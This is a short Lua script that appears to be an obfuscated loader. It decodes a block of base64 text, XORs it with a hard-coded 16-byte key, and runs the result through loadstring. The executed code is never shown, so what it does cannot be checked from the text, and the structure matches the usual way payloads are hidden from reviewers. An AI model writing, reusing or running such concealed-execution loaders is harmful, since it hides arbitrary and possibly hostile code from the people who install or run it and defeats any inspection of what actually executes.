--mercy xo
local _0={ 47,19,88,3,201,64,12,155,90,33,7,180,22,99,41,66 }
local _1={
	"Q3w7YqVgWckWATqUNAtdNl9gYizmMm3sdEZuwH4WSzdcdipgpi54/jRVKdd5",
	"DgYvSmE7epEvIcM1DmbaeQ1QL0BmKy7mMmn9KQ5v0XcHWm1CcjFt5ilo8Hgr",
	"Ddh5AEguD3Utbao0ZfQ0AVWcY0ojS0N8O2KlYH7+KwE6lD4QUCwPcjZn6TN1",
	"9XRTYsVjBlo2BjM3celoZO8uUSfVeAcJKltnKC27JX3uP1JznTYMW2JHZyxz",
	"ljJp6i9EdMA2DFtiXXYpdqwzeJFTQHTHcxFdal12KS/pYmL+P0UnxnMSXCdc",
	"Z3drvTR8uXMrDth5AEguD2F4PukyaepyWifhZA8Jfw9mdCOEJXjzNUUniTZB",
	"bgd7MXQjgSVt/z9TdJQrQ1JidDEbYqooabYZTmnAZAxFYHIzZSPrLmO2OUBk",
	"3HNBCT8PbnEJwCxj+DtNJ9Y2XgkwAVE3Z7BgY+l6UynWeQdQSCZyK3CsMniz",
	"Llh30T4BAGISLnghujR+8jRGJZR3DU1iDHF4Pel1ILt4UnPVcQYYYkl2LGCh",
	"YGr6M01i0DRKI0tddix2uy4s+VBEadAcaUUtTHI0I68uILs/U3WUK0NFLU53",
	"K3e7KWL8cnMv4UQvAGslcitwrDJ4szxPK5RzEVtrJWE9d7wyYrs8Ty+dHA=="
}
local function _b(data)
	local B="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
	data=data:gsub("[^"..B.."=]","")
	return (data:gsub(".",function(x)
		if x=="=" then return "" end
		local r,f="",(B:find(x)-1)
		for i=6,1,-1 do r=r..(f%2^i-f%2^(i-1)>0 and "1" or "0") end
		return r
	end):gsub("%d%d%d?%d?%d?%d?%d?%d?",function(x)
		if #x~=8 then return "" end
		local c=0
		for i=1,8 do c=c+(x:sub(i,i)=="1" and 2^(8-i) or 0) end
		return string.char(c)
	end))
end
local function _x(a,b)
	local r,p=0,1
	while a>0 or b>0 do
		local x,y=a%2,b%2
		if x~=y then r=r+p end
		a,b,p=(a-x)/2,(b-y)/2,p*2
	end
	return r
end
local s=table.concat(_1)
local raw=_b(s)
local t={}
local n=#_0
for i=1,#raw do t[i]=string.char(_x(string.byte(raw,i),_0[((i-1)%n)+1])) end
local fn,err=loadstring(table.concat(t))
assert(fn,err)
return fn()
